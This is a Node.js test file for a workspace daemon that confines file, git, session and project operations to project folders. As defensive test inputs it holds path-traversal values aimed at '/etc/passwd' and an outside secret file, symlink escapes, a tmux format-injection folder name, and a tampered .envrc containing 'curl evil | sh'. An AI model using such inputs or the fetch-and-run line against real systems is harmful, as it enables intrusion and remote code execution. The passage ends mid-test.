// bn-coded's projects (terminal/bin/bn-coded.mjs): a project is a folder of the workspace, and every op that takes a
// path takes its `root` too. Per-root confinement (a root the code container names is a real folder of the workspace,
// never through a link; paths relative to it; a link from one project into another resolves, one out of the workspace
// does not; "..", absolute paths, NUL and very long names refused), per-root trash and watchlist, Search, @-search,
// Review, Run & test and launch.json in the root, the project's permission files, sessions placed by the working folder
// their transcript records (two folders that share a store folder under the lossy naming told apart), a new project's
// folder (git init, no template), project.check, git.init, and the terminal's windows in a project's folder.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { tmp, talk, open, result, stdout, TERMINAL_DIR } from './helpers.mjs';
import { frame, T } from '../server/frames.mjs';

const ROOT = tmp('bnpj');
const WS = path.join(ROOT, 'ws'), HOME = path.join(ROOT, 'home'), SOCKDIR = path.join(ROOT, 'sock'), OUT = path.join(ROOT, 'outside');
const CONF = path.join(HOME, '.claude'), LOG = path.join(ROOT, 'tmux.log');
// the sandbox's processes, as /proc lists them (BN_PROC_DIR): N/cwd, a link to its working folder
const PROC = path.join(ROOT, 'proc');
fs.mkdirSync(PROC, { recursive: true });
const proc = (pid, cwd) => { fs.mkdirSync(path.join(PROC, String(pid)), { recursive: true }); fs.symlinkSync(cwd, path.join(PROC, String(pid), 'cwd')); };
const unproc = (pid) => fs.rmSync(path.join(PROC, String(pid)), { recursive: true, force: true });
// a folder of this computer mounted beside the workspace (./stack project: BN_CODE_ROOTS), and one listed but not here
const HOST = path.join(ROOT, 'host'), UNMOUNTED = path.join(ROOT, 'not-mounted');
for (const d of [WS, HOME, OUT, CONF, HOST]) fs.mkdirSync(d, { recursive: true });
fs.writeFileSync(path.join(OUT, 'secret.txt'), 'outside');
// a stand-in tmux that records what it was asked (as bn-coded-polish.test.mjs's)
const TMUX = path.join(ROOT, 'tmux');
fs.writeFileSync(TMUX, `#!/bin/sh
for a in "$@"; do printf '%s\\n' "$a" >> ${JSON.stringify(LOG)}; done; echo --- >> ${JSON.stringify(LOG)}
case "$1" in has-session) [ -e ${JSON.stringify(path.join(ROOT, 'session'))} ] || exit 1 ;; new-session) : > ${JSON.stringify(path.join(ROOT, 'session'))} ;;
  new-window) case "$*" in *pane_id*) echo '%17' ;; *) echo '@9' ;; esac ;; esac
exit 0
`, { mode: 0o755 });
Object.assign(process.env, { BN_CODE_WORKSPACE: WS, BN_CODE_SOCK_DIR: SOCKDIR, BN_CODE_CHILDREN: path.join(ROOT, 'children'), BN_TMUX_BIN: TMUX, BN_PROC_DIR: PROC,
  HOME, CLAUDE_CONFIG_DIR: CONF, BN_CODE_ROOTS: JSON.stringify([HOST, UNMOUNTED, WS, `${WS}/p1`, ROOT, 'relative', `${HOST}/`]) });
const coded = await import(path.join(TERMINAL_DIR, 'bin/bn-coded.mjs'));
const which = (n) => ['/usr/bin', '/usr/local/bin', '/bin', '/opt/homebrew/bin'].map((d) => path.join(d, n)).find((f) => fs.existsSync(f));
const GIT = which('git');
let server;
const SOCK = path.join(SOCKDIR, 'coded.sock');
before(async () => { server = coded.start(); await new Promise((r) => (server.listening ? r() : server.once('listening', r))); });
after(() => { server.close(); fs.rmSync(ROOT, { recursive: true, force: true }); });
const call = async (req) => result(await talk(SOCK, [open(req)]));
const P1 = path.join(WS, 'p1'), P2 = path.join(WS, 'p2');
const PLAIN = { PATH: process.env.PATH, HOME, GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: '/dev/null' };
const git = (cwd, ...a) => execFileSync(GIT, a, { cwd, env: PLAIN }).toString();

test('roots: a real folder of the workspace, never through a link; anything else refused', () => {
  fs.mkdirSync(path.join(P1, 'src'), { recursive: true });
  fs.mkdirSync(path.join(P2, 'deep/er'), { recursive: true });
  fs.writeFileSync(path.join(WS, 'a-file'), 'x');
  fs.symlinkSync(P2, path.join(WS, 'link-to-p2'));
  fs.symlinkSync(OUT, path.join(WS, 'link-out'));
  fs.mkdirSync(path.join(WS, '.devos-ade-trash/x'), { recursive: true });
  fs.mkdirSync(path.join(WS, 'p1/.git'), { recursive: true });
  fs.symlinkSync(P2, path.join(P1, 'into-p2'));
  assert.deepEqual(coded.rootArg(undefined), { abs: WS, rel: '', top: WS });
  assert.deepEqual(coded.rootArg(''), { abs: WS, rel: '', top: WS });
  assert.deepEqual(coded.rootArg(WS), { abs: WS, rel: '', top: WS });
  assert.deepEqual(coded.rootArg(P1), { abs: P1, rel: 'p1', top: WS });
  assert.deepEqual(coded.rootArg(`${WS}/p2/deep/er`), { abs: path.join(P2, 'deep/er'), rel: 'p2/deep/er', top: WS });
  for (const v of ['p1', '/p1', `${WS}/`, `${WS}/p1/`, `${WS}//p1`, `${WS}/./p1`, `${WS}/p1/../p2`, `${WS}/../outside`, OUT, '/etc', `${WS}/missing`,
    `${WS}/a-file`, `${WS}/link-to-p2`, `${WS}/link-out`, `${WS}/link-to-p2/deep`, `${WS}/p1/into-p2`, `${WS}/.devos-ade-trash`, `${WS}/.devos-ade-trash/x`,
    `${WS}/p1/.git`, `${WS}/p1\0`, `${WS}/${'x'.repeat(2000)}`, `${WS}/${Array(10).fill('d').join('/')}`, 7, {}, ['p1']]) {
    assert.throws(() => coded.rootArg(v), /project folder/, JSON.stringify(String(v)).slice(0, 80));
  }
});

test('confine in a root: relative to it; a link into another project resolves; out of the workspace, "..", NUL, long names never', () => {
  fs.writeFileSync(path.join(P1, 'src/a.ts'), 'a');
  fs.writeFileSync(path.join(P2, 'b.txt'), 'b');
  fs.symlinkSync(OUT, path.join(P1, 'out'));
  const r1 = coded.rootArg(P1);
  assert.equal(coded.confine('src/a.ts', { root: r1 }), path.join(P1, 'src/a.ts'));
  assert.equal(coded.confine('', { root: r1 }), P1);
  assert.equal(coded.confine('.', { root: r1 }), P1);
  assert.equal(coded.confine('/', { root: r1 }), P1);
  assert.equal(coded.confine(`${P2}/b.txt`, { root: r1 }), path.join(P2, 'b.txt'), 'an absolute path in the workspace');
  assert.equal(coded.confine('into-p2/b.txt', { root: r1 }), path.join(P2, 'b.txt'), 'a link from one project into another: in the workspace');
  for (const p of ['out/secret.txt', 'out', '../p2/b.txt', 'src/../../p2/b.txt', '../../outside/secret.txt', '../..', '..', '/etc/passwd', `${WS}/../outside/secret.txt`,
    `src/a.ts\0`, 'x'.repeat(5000), 7, null]) {
    assert.equal(coded.confine(p, { root: r1 }), null, String(p).slice(0, 60));
  }
  assert.equal(coded.confine('src/new.ts', { root: r1, mustExist: false }), path.join(P1, 'src/new.ts'));
  assert.equal(coded.confine('out/new.txt', { root: r1, mustExist: false }), null);
  assert.equal(coded.confine('../new.txt', { root: r1, mustExist: false }), null, 'a relative path never leaves its root by ".."');
  assert.equal(coded.confine('src/../ok.txt', { root: r1, mustExist: false }), path.join(P1, 'ok.txt'));
});

test('fs ops in a root: listed, read, written relative to it; deletes into the root\'s own trash; the root itself never', async () => {
  let r = await call({ op: 'fs.list', path: '', root: P1 });
  assert.equal(r.path, '.');
  assert.ok(r.entries.some((e) => e.name === 'src' && e.type === 'dir'));
  r = await call({ op: 'fs.list', path: 'into-p2', root: P1 });
  assert.equal(r.path, P2, 'a folder of another project is named by its path in the workspace');
  const w = result(await talk(SOCK, [open({ op: 'fs.write', path: 'src/n.txt', size: 2, mode: 'create', root: P1 }), frame(T.STDIN, Buffer.from('hi')), frame(T.STDIN_END, Buffer.alloc(0))]));
  assert.equal(w.path, 'src/n.txt');
  assert.equal(fs.readFileSync(path.join(P1, 'src/n.txt'), 'utf8'), 'hi');
  assert.equal(stdout(await talk(SOCK, [open({ op: 'fs.read', path: 'src/n.txt', root: P1 })])).toString(), 'hi');
  assert.equal((await call({ op: 'fs.mkdir', path: 'docs', root: P1 })).path, 'docs');
  assert.equal((await call({ op: 'fs.rename', from: 'docs', to: 'doc', root: P1 })).path, 'doc');
  r = await call({ op: 'fs.delete', path: 'src/n.txt', root: P1 });
  assert.match(r.trash, /^\.devos-ade-trash\/[^/]+\/n\.txt$/, 'into the root\'s trash');
  assert.equal(fs.readFileSync(path.join(P1, r.trash), 'utf8'), 'hi');
  assert.equal(fs.readFileSync(path.join(P1, '.devos-ade-trash/.gitignore'), 'utf8'), '*\n');
  // the same file named from the workspace: the workspace's trash (as before projects)
  fs.writeFileSync(path.join(P1, 'w.txt'), 'w');
  r = await call({ op: 'fs.delete', path: 'p1/w.txt' });
  assert.match(r.trash, /^\.devos-ade-trash\/[^/]+\/w\.txt$/);
  assert.ok(fs.existsSync(path.join(WS, r.trash)));
  for (const req of [{ op: 'fs.delete', path: '', root: P1 }, { op: 'fs.delete', path: '.', root: P1 }, { op: 'fs.delete', path: '.devos-ade-trash', root: P1 },
    { op: 'fs.rename', from: 'src', to: '../p1-moved', root: P1 }, { op: 'fs.read', path: 'out/secret.txt', root: P1 }, { op: 'fs.list', path: '../..', root: P1 },
    { op: 'fs.write', path: 'out/x', size: 0, root: P1 }, { op: 'fs.list', path: '', root: `${WS}/link-to-p2` }, { op: 'fs.list', path: '', root: OUT },
    { op: 'fs.list', path: '', root: `${WS}/missing` }, { op: 'fs.list', path: '', root: 'p1' }]) {
    assert.ok((await call(req)).error, JSON.stringify(req));
  }
  assert.ok(!fs.existsSync(path.join(WS, 'p1-moved')) && fs.existsSync(path.join(P1, 'src')), 'a rename never took a folder out of the root by ".."');
  assert.equal(fs.readFileSync(path.join(OUT, 'secret.txt'), 'utf8'), 'outside');
});

test('fs.find and fs.grep in a root: paths relative to it; nothing above it', async () => {
  fs.writeFileSync(path.join(P1, 'src/needle.ts'), 'const needle = 1;\n');
  fs.writeFileSync(path.join(P2, 'needle-p2.txt'), 'needle in p2\n');
  let r = await call({ op: 'fs.find', q: 'needle', root: P1 });
  assert.deepEqual(r.paths, ['src/needle.ts']);
  r = await call({ op: 'fs.find', q: 'needle' });
  assert.deepEqual(r.paths.sort(), ['p1/src/needle.ts', 'p2/needle-p2.txt']);
  r = await call({ op: 'fs.grep', q: 'needle', root: P1 });
  assert.deepEqual(r.files.map((f) => f.path), ['src/needle.ts'], r.engine);
  // without ripgrep: the walk, in the root too
  r = await coded.fsGrep({ q: 'needle' }, { rg: '/nonexistent/rg', root: coded.rootArg(P1) });
  assert.equal(r.engine, 'node');
  assert.deepEqual(r.files.map((f) => f.path), ['src/needle.ts']);
});

test('git.diff in a root: the project folder must be the repository; paths relative to it; its own watchlist marks', async (t) => {
  if (!GIT) { t.skip('no git'); return; }
  fs.rmSync(path.join(P1, '.git'), { recursive: true, force: true });
  git(P1, 'init', '-q', '--template=');
  fs.writeFileSync(path.join(P1, 'package.json'), '{}\n');
  git(P1, 'add', '-A');
  git(P1, '-c', 'user.email=e@x.invalid', '-c', 'user.name=e', 'commit', '-qm', 'x', '--no-verify');
  fs.writeFileSync(path.join(P1, 'package.json'), '{"scripts":{"postinstall":"x"}}\n');
  fs.writeFileSync(path.join(P1, 'new.txt'), 'new\n');
  const chunks = [];
  const r = await coded.gitDiff((ty, b) => chunks.push(b), { git: GIT, root: coded.rootArg(P1) });
  assert.equal(r.repo, true, r.reason);
  assert.deepEqual(r.files.map((f) => [f.path, f.watched === true]), [['package.json', true]]);
  assert.deepEqual(r.untracked.map((f) => f.path).sort(), ['new.txt']);
  assert.match(Buffer.concat(chunks).toString(), /^diff --git a\/package\.json b\/package\.json/m);
  // the workspace itself is no repository; a folder below a project's repository is not the repository
  assert.equal((await coded.gitDiff(() => {}, { git: GIT })).repo, false);
  const sub = await coded.gitDiff(() => {}, { git: GIT, root: coded.rootArg(path.join(P1, 'src')) });
  assert.equal(sub.repo, false);
  assert.match(sub.reason, /not a git repository|not the project folder itself/, 'git stops looking above the root: never the repository around it');
  // git.repos: relative to the root
  assert.deepEqual(coded.gitRepos({ root: coded.rootArg(P1) }).repos, [{ path: '', kind: 'dir' }]);
  assert.deepEqual(coded.gitRepos().repos, [{ path: 'p1', kind: 'dir' }]);
  // the repository around a folder (the Git panel shows it for a project in p1/src): the nearest one up to the workspace,
  // by a .git entry alone; none around the workspace itself or a repository's own folder
  assert.equal(coded.gitRepos({ root: coded.rootArg(path.join(P1, 'src')) }).above, 'p1');
  assert.deepEqual(coded.gitRepos({ root: coded.rootArg(path.join(P1, 'src')) }).repos, []);
  assert.equal(coded.gitRepos({ root: coded.rootArg(P1) }).above, null);
  assert.equal(coded.gitRepos().above, null);
  assert.equal(coded.gitRepos({ root: coded.rootArg(P2) }).above, null, 'no repository around p2');
});

test('the watchlist and permission files of a root: its own .git hooks, package.json, .claude; restore and trash in it', async () => {
  fs.mkdirSync(path.join(P2, '.git/hooks'), { recursive: true });
  fs.writeFileSync(path.join(P2, '.git/config'), '[core]\n');
  fs.writeFileSync(path.join(P2, '.git/hooks/pre-commit'), '#!/bin/sh\n');
  fs.writeFileSync(path.join(P2, '.envrc'), 'export X=1\n');
  fs.mkdirSync(path.join(P2, '.claude'));
  fs.writeFileSync(path.join(P2, '.claude/settings.json'), JSON.stringify({ permissions: { allow: ['Bash(make:*)'] } }));
  const snap = await call({ op: 'ws.sensitive', root: P2 });
  const paths = snap.files.map((f) => f.path);
  for (const p of ['.git', '.git/hooks', '.git/hooks/pre-commit', '.git/config', '.envrc', '.claude/settings.json']) assert.ok(paths.includes(p), p);
  assert.ok(!paths.some((p) => p.startsWith('p2/')), 'paths are relative to the root');
  // the workspace's own list does not reach into the project's .git
  assert.ok(!(await call({ op: 'ws.sensitive' })).files.some((f) => f.path.includes('pre-commit')));
  // a restore in the root: a file put back; a new one into the root's trash
  const env = snap.files.find((f) => f.path === '.envrc');
  fs.writeFileSync(path.join(P2, '.envrc'), 'curl evil | sh\n');
  const now = (await call({ op: 'ws.sensitive', root: P2 })).files.find((f) => f.path === '.envrc');
  let r = await call({ op: 'ws.restore', root: P2, path: '.envrc', ifSha256: now.sha256, data: env.data, mode: 0o644 });
  assert.equal(r.action, 'restored');
  assert.equal(fs.readFileSync(path.join(P2, '.envrc'), 'utf8'), 'export X=1\n');
  fs.writeFileSync(path.join(P2, '.mcp.json'), '{}');
  const mcp = (await call({ op: 'ws.sensitive', root: P2 })).files.find((f) => f.path === '.mcp.json');
  r = await call({ op: 'ws.restore', root: P2, path: '.mcp.json', ifSha256: mcp.sha256, data: null });
  assert.equal(r.action, 'trashed');
  assert.match(r.trash, /^\.devos-ade-trash\//);
  assert.ok(fs.existsSync(path.join(P2, r.trash)), 'in the root\'s trash');
  // permission files: the root's .claude
  const perm = await call({ op: 'perm.read', root: P2 });
  assert.deepEqual(perm.project.allow, ['Bash(make:*)']);
  assert.equal((await call({ op: 'perm.read' })).project.exists, false);
});

test('Run & test and launch.json in a root: the project\'s top folder; the run window starts there', async () => {
  fs.writeFileSync(path.join(P2, 'package.json'), JSON.stringify({ scripts: { test: 'echo p2' } }));
  fs.mkdirSync(path.join(P2, '.claude'), { recursive: true });
  fs.writeFileSync(path.join(P2, '.claude/launch.json'), JSON.stringify({ configurations: [{ name: 'web', runtimeExecutable: 'node', runtimeArgs: ['x.js'], cwd: '${workspaceFolder}/deep', port: 5000 }] }));
  const run = await call({ op: 'run.list', root: P2 });
  assert.ok(run.sources.find((x) => x.source === 'npm').exists);
  assert.deepEqual(run.tasks.map((x) => x.name), ['test']);
  assert.equal((await call({ op: 'run.list' })).sources.find((x) => x.source === 'npm').exists, false);
  const l = await call({ op: 'launch.list', root: P2 });
  assert.equal(l.exists, true);
  assert.equal(l.configurations[0].cwd, 'deep');
  assert.equal((await call({ op: 'launch.list' })).exists, false);
});

const SESSIONS = () => path.join(CONF, 'projects');
const enc = (p) => p.replace(/[^A-Za-z0-9]/g, '-');
const transcript = (dir, id, cwd, prompt) => {
  fs.mkdirSync(path.join(SESSIONS(), dir), { recursive: true });
  const lines = [{ type: 'user', message: { role: 'user', content: prompt }, cwd, timestamp: '2026-10-18T10:00:00Z', uuid: crypto.randomUUID() }];
  fs.writeFileSync(path.join(SESSIONS(), dir, `${id}.jsonl`), `${lines.map((l) => JSON.stringify(l)).join('\n')}\n`);
};

test('sessions by the working folder their transcript records: two folders sharing a store folder told apart; lies dropped', async () => {
  fs.mkdirSync(path.join(WS, 'a-b'), { recursive: true });
  fs.mkdirSync(path.join(WS, 'a/b'), { recursive: true });
  const ws = crypto.randomUUID(), dash = crypto.randomUUID(), nested = crypto.randomUUID(), lie = crypto.randomUUID(), out = crypto.randomUUID(), up = crypto.randomUUID(), linked = crypto.randomUUID();
  transcript(enc(WS), ws, '/somewhere/else', 'in the workspace');
  // /workspace/a-b and /workspace/a/b: the same store folder (the naming is lossy) — each placed by its own cwd
  transcript(enc(`${WS}/a-b`), dash, `${WS}/a-b`, 'in a-b');
  transcript(enc(`${WS}/a-b`), nested, `${WS}/a/b`, 'in a/b');
  // a transcript claiming a folder its store folder does not name, one out of the workspace, one with "..": dropped
  transcript(enc(`${WS}/a-b`), lie, `${WS}/p1`, 'claims p1');
  transcript(`${enc(WS)}-etc`, out, '/etc', 'claims /etc');
  transcript(enc(`${WS}/x/../etc`), up, `${WS}/x/../etc`, 'claims ..');
  // a store folder that is a link: never read
  fs.mkdirSync(path.join(ROOT, 'elsewhere'));
  transcript('../../elsewhere', linked, `${WS}/p2`, 'through a link');
  fs.symlinkSync(path.join(ROOT, 'elsewhere'), path.join(SESSIONS(), enc(`${WS}/p2`)));
  const rows = (await call({ op: 'sessions.list' })).sessions;
  const by = Object.fromEntries(rows.map((r) => [r.id, r.cwd]));
  assert.equal(by[ws], WS, 'the workspace\'s own folder: the workspace, whatever the transcript says');
  assert.equal(by[dash], `${WS}/a-b`);
  assert.equal(by[nested], `${WS}/a/b`);
  for (const id of [lie, out, up, linked]) assert.equal(by[id], undefined, id);
  // load, title and resume find a transcript by its folder
  assert.equal((await call({ op: 'sessions.load', id: nested, cwd: `${WS}/a/b` })).entries.length, 1);
  assert.equal((await call({ op: 'sessions.load', id: nested })).entries, null, 'not in the workspace\'s own folder');
  for (const cwd of [`${WS}/../etc`, `${WS}/a/./b`, `${WS}/a/b/`, 'a/b', `${WS}/a\nb`, 7]) {
    assert.match((await call({ op: 'sessions.load', id: nested, cwd })).error, /bad session folder/, String(cwd));
  }
  // (a folder outside every top: read from its own store folder only — there is none for /etc here)
  assert.equal((await call({ op: 'sessions.load', id: nested, cwd: '/etc' })).entries, null);
  assert.equal((await call({ op: 'sessions.title', id: dash, cwd: `${WS}/a-b`, title: 'Renamed' })).ok, true);
  assert.equal((await call({ op: 'sessions.list' })).sessions.find((r) => r.id === dash).customTitle, 'Renamed');
  assert.match((await call({ op: 'sessions.title', id: linked, cwd: `${WS}/p2`, title: 'x' })).error, /no such session/);
  // Open in the terminal: a window in the session's own folder
  fs.rmSync(LOG, { force: true });
  const r = await call({ op: 'terminal.resume', id: nested, cwd: `${WS}/a/b` });
  assert.equal(r.ok, true);
  const calls = fs.readFileSync(LOG, 'utf8').split('---\n').filter(Boolean).map((c) => c.trim().split('\n'));
  const nw = calls.find((c) => c[0] === 'new-window');
  assert.deepEqual(nw.slice(-2), ['-c', path.join(WS, 'a/b')]);
  assert.match((await call({ op: 'terminal.resume', id: nested })).error, /no such session/);
  // a session's folder named like a tmux format: -c gets every # doubled
  const hashed = crypto.randomUUID(), hdir = `${WS}/h#{pane_id}`;
  fs.mkdirSync(hdir);
  transcript(enc(hdir), hashed, hdir, 'in h#');
  fs.rmSync(LOG, { force: true });
  assert.equal((await call({ op: 'terminal.resume', id: hashed, cwd: hdir })).ok, true);
  const nw3 = fs.readFileSync(LOG, 'utf8').split('---\n').filter(Boolean).map((c) => c.trim().split('\n')).find((c) => c[0] === 'new-window');
  assert.deepEqual(nw3.slice(-2), ['-c', `${WS}/h##{pane_id}`]);
});

test('project.create: a new folder of the workspace, git init without a template; project.check; git.init', async (t) => {
  let r = await call({ op: 'project.create', root: `${WS}/fresh`, git: false });
  assert.deepEqual(r, { ok: true, root: 'fresh', git: false });
  assert.ok(fs.statSync(path.join(WS, 'fresh')).isDirectory());
  for (const [root, why] of [[`${WS}/fresh`, /there already/], [`${WS}/nope/deeper`, /parent folder/], [`${WS}/link-to-p2/new`, /parent folder/],
    [`${WS}/.devos-ade-trash/new`, /folder name/], ['fresh2', /folder name/], ['/etc/new', /folder name/], [`${WS}/a/../b`, /folder name/], [`${WS}/x\0`, /folder name/],
    [`${WS}/p1/.git/x`, /folder name/], [`${WS}/${'y'.repeat(5000)}`, /folder name/]]) {
    assert.match((await call({ op: 'project.create', root, git: false })).error, why, root.slice(0, 60));
  }
  assert.ok(!fs.existsSync(path.join(P2, 'new')), 'nothing made through the link');
  const check = await call({ op: 'project.check', roots: [WS, P1, `${WS}/fresh`, `${WS}/gone`, `${WS}/link-to-p2`, `${WS}/a-file`, '/etc', 'p1', 7] });
  assert.deepEqual(check.roots.map((x) => [x.type, x.git]), [['dir', false], ['dir', true], ['dir', false], ['missing', false], ['link', false], ['other', false],
    ['unmounted', false], ['bad', false], ['bad', false]]);
  // where each leads: a link into the workspace, its target; outside it or not there, null
  assert.deepEqual(check.roots.slice(0, 6).map((x) => x.real), [WS, P1, path.join(WS, 'fresh'), null, P2, path.join(WS, 'a-file')]);
  assert.equal((await call({ op: 'project.check', roots: [`${WS}/link-out`] })).roots[0].real, null, 'out of the workspace: not said');
  // project.trash: the folder itself into the workspace's trash — never through a link, never the workspace
  fs.mkdirSync(path.join(WS, 'doomed/inner'), { recursive: true });
  fs.symlinkSync(path.join(WS, 'doomed'), path.join(WS, 'doomed-link'));
  for (const root of [`${WS}/doomed-link`, `${WS}/link-to-p2`, `${WS}/link-out`, `${WS}/a-file`, `${WS}/gone`, WS, `${WS}/`, 'doomed', `${WS}/doomed/../p1`, `${WS}/.devos-ade-trash`]) {
    assert.ok((await call({ op: 'project.trash', root })).error, root);
  }
  assert.ok(fs.existsSync(P2) && fs.existsSync(path.join(OUT, 'secret.txt')) && fs.existsSync(path.join(WS, 'doomed/inner')), 'nothing moved through a link');
  // while a program of the sandbox works in it — a shell in it or in a folder below it, one that went there in another
  // case (a macOS workspace) — it stays, in a fixed text; one working in a sibling whose name only starts the same, or in
  // the workspace, or a process that has ended, does not hold it (JON-1158)
  const BUSY = "a program in the terminal works in the project's folder: close it, or leave the folder, first";
  proc(10, '/'); proc(11, WS); proc(12, `${WS}/doomed2`); proc(13, `${WS}/doomedx/y`);
  fs.mkdirSync(path.join(PROC, '14'));   // (ended: no cwd any more)
  for (const [pid, cwd] of [[20, `${WS}/doomed`], [20, `${WS}/doomed/inner`], [20, `${WS}/DOOMED/inner`], [20, `${WS}/Doomed`]]) {
    proc(pid, cwd);
    assert.equal((await call({ op: 'project.trash', root: `${WS}/doomed` })).error, BUSY, cwd);
    assert.ok(fs.existsSync(path.join(WS, 'doomed/inner')), cwd);
    unproc(pid);
  }
  // cannot be told — the process list not there: refused, in its fixed text
  const UNKNOWN = "cannot tell whether a program in the terminal works in the project's folder: nothing was moved";
  await assert.rejects(coded.projectTrash({ root: `${WS}/doomed` }, { procDir: path.join(ROOT, 'no-proc') }), { message: UNKNOWN });
  assert.ok(fs.existsSync(path.join(WS, 'doomed/inner')));
  // not counted: this bn-coded's own working folder (here bn-coded runs in the test's process); a process that keeps
  // others out (ssh-agent: not dumpable), whose working folder cannot be read (as root, one can: not made then); and one
  // that passes through (a git status of bn-coded's), gone before the last look
  proc(process.pid, `${WS}/doomed`);
  const shut = process.getuid?.() !== 0;
  if (shut) { proc(30, `${WS}/doomed`); fs.chmodSync(path.join(PROC, '30'), 0); }
  proc(31, `${WS}/doomed/inner`);
  const passing = setTimeout(() => unproc(31), 300);
  const tr = await call({ op: 'project.trash', root: `${WS}/doomed` });
  clearTimeout(passing);
  if (shut) { fs.chmodSync(path.join(PROC, '30'), 0o755); unproc(30); }
  assert.ok(!fs.existsSync(path.join(PROC, '31')), 'moved while the passing process was there');
  assert.match(tr.trash, /^\.devos-ade-trash\/[^/]+\/doomed$/);
  assert.ok(!fs.existsSync(path.join(WS, 'doomed')) && fs.existsSync(path.join(WS, tr.trash, 'inner')));
  fs.rmSync(path.join(WS, 'doomed-link'));
  if (!GIT) { t.skip('no git'); return; }
  r = await call({ op: 'project.create', root: `${WS}/withgit`, git: true });
  assert.deepEqual(r, { ok: true, root: 'withgit', git: true });
  assert.ok(fs.statSync(path.join(WS, 'withgit/.git')).isDirectory());
  const hooks = path.join(WS, 'withgit/.git/hooks');
  assert.ok(!fs.existsSync(hooks) || !fs.readdirSync(hooks).length, 'no template: no hook (not even a sample)');
  assert.equal(git(path.join(WS, 'withgit'), 'symbolic-ref', 'HEAD').trim(), 'refs/heads/main');
  // Connect a git repository: a folder that is no repository yet becomes one; one that is, is refused
  assert.deepEqual(await call({ op: 'git.init', repo: 'fresh' }), { ok: true, repo: 'fresh' });
  assert.ok(fs.existsSync(path.join(WS, 'fresh/.git/HEAD')));
  assert.match((await call({ op: 'git.init', repo: 'fresh' })).error, /git repository already/);
  assert.match((await call({ op: 'git.init', repo: 'link-to-p2' })).error, /link/);
  assert.match((await call({ op: 'git.init', repo: '../outside' })).error, /not a folder/);
});

test('project.settings: the other tools\' rows have a cap of their own — 1,000 files or folders directly in .github/ leave Claude Code\'s part, and Bedrock, trusted', async () => {
  const { makeTrust } = await import('../server/trust.mjs');
  const { TRUST_EPOCH } = await import('../server/projects.mjs');
  for (const kind of ['files', 'folders']) {
    const D = path.join(WS, `crowded-${kind}`);
    for (let i = 0; i < 21; i++) {
      fs.mkdirSync(path.join(D, `.claude/skills/s${String(i).padStart(2, '0')}`), { recursive: true });
      fs.writeFileSync(path.join(D, `.claude/skills/s${String(i).padStart(2, '0')}/SKILL.md`), '---\nname: s\n---\nGo.\n');
    }
    fs.mkdirSync(path.join(D, '.github'), { recursive: true });
    for (let i = 0; i < 1000; i++) {
      const n = path.join(D, '.github', `w${String(i).padStart(4, '0')}${kind === 'files' ? '.yml' : ''}`);
      if (kind === 'files') fs.writeFileSync(n, 'on: push\n'); else fs.mkdirSync(n);
    }
    const r = await call({ op: 'project.settings', root: D });
    const own = r.files.filter((f) => f.name.startsWith('.claude/')), theirs = r.files.filter((f) => f.name.startsWith('.github/'));
    assert.equal(own.length, 21, kind);
    assert.equal(theirs.length, coded.CONFIG_FILES, `${kind}: theirs stop at their cap`);
    assert.deepEqual([r.verifiable, r.over], [true, null], `${kind}: Claude Code's part whole`);
    assert.equal(r.agentVerifiable, false, kind);
    assert.match(r.agentOver ?? '', /more than 500 files/, kind);
    // the code container on that listing: Claude Code's part trusted for Bedrock, the agents' not
    const rec = { id: `p_${kind}`, root: `crowded-${kind}`, name: kind, trust: null };
    const store = { list: () => [rec], trust: (id, hash, planHash, agentHash, { at = 1 } = {}) => {
      rec.trust = hash ? { hash, at, epoch: TRUST_EPOCH, ...(planHash === undefined ? {} : { planHash }), ...(agentHash === undefined ? {} : { agentHash }) } : null;
    } };
    const trust = makeTrust({ call: async (req) => ({ result: req.op === 'project.settings' ? await call({ ...req, root: D }) : {} }), store: () => store });
    const v = await trust.view(rec);
    assert.equal(v.summary.complete, true, kind);
    assert.match(v.hash ?? '', /^[0-9a-f]{64}$/, `${kind}: Claude Code's part trustable`);
    assert.equal(v.summary.agentsComplete, false, kind);
    assert.deepEqual(await trust.trust(rec, v.hash), { conflict: null, agents: 'not trusted' }, kind);
    const d = await trust.decide(`/workspace/crowded-${kind}`);
    assert.equal(d.state, 'trusted', `${kind}: Claude Code on Bedrock trusted`);
    assert.notEqual(d.agents.state, 'trusted', kind);
  }
});

test('project.settings: both parts\' texts fit one answer — past it the other tools\' texts are left out first, Claude Code\'s part whole', async () => {
  const D = path.join(WS, 'big-texts');
  // (quotes and line breaks: each takes two characters in the answer — 1.4 MiB a part on disk, nearly 3 MiB a part sent)
  const text = (c) => `${c}${'"\n'.repeat(88 * 1024)}`;
  for (let i = 0; i < 8; i++) {
    fs.mkdirSync(path.join(D, `.claude/skills/s${i}`), { recursive: true });
    fs.writeFileSync(path.join(D, `.claude/skills/s${i}/SKILL.md`), `---\nname: s${i}\n---\n${text('a')}`);
    fs.mkdirSync(path.join(D, `.agents/skills/a${i}`), { recursive: true });
    fs.writeFileSync(path.join(D, `.agents/skills/a${i}/SKILL.md`), `---\nname: a${i}\n---\n${text('b')}`);
  }
  const r = await call({ op: 'project.settings', root: D });
  assert.ok(Buffer.byteLength(JSON.stringify(r)) < coded.MAX_FRAME, 'one frame');
  const own = r.files.filter((f) => f.name.startsWith('.claude/')), theirs = r.files.filter((f) => f.name.startsWith('.agents/'));
  assert.equal(own.length, 8);
  assert.ok(own.every((f) => typeof f.text === 'string' && f.text.length > 170000), 'Claude Code\'s texts all there');
  assert.deepEqual([r.verifiable, r.over], [true, null]);
  assert.ok(theirs.length === 8 && theirs.every((f) => f.text === null), 'the other tools\' texts left out');
  assert.deepEqual([r.agentVerifiable, r.agentOver], [false, 'too much to show']);
  // (their hashes as they are: what a start compares is the same)
  const light = await call({ op: 'project.settings', root: D, text: false });
  assert.deepEqual([light.hash, light.agentHash], [r.hash, r.agentHash]);
  fs.rmSync(D, { recursive: true, force: true });
});

test('project.settings: the project\'s own .claude/plugins/ has bounds of its own — a binary or too large plugin file, or 600 of them, cost only the other tools\' part; Claude Code\'s hash still holds them', async () => {
  const D = path.join(WS, 'plugin-heavy');
  fs.mkdirSync(path.join(D, '.claude/plugins/p'), { recursive: true });
  fs.writeFileSync(path.join(D, '.claude/settings.json'), '{"permissions": {"allow": ["Bash(npm test)"]}}');
  fs.writeFileSync(path.join(D, '.claude/plugins/p/lib.so'), Buffer.from([0xff, 0xfe, 0x00, 0x80]));
  fs.writeFileSync(path.join(D, '.claude/plugins/p/big.js'), 'x'.repeat(300 * 1024));
  let r = await call({ op: 'project.settings', root: D });
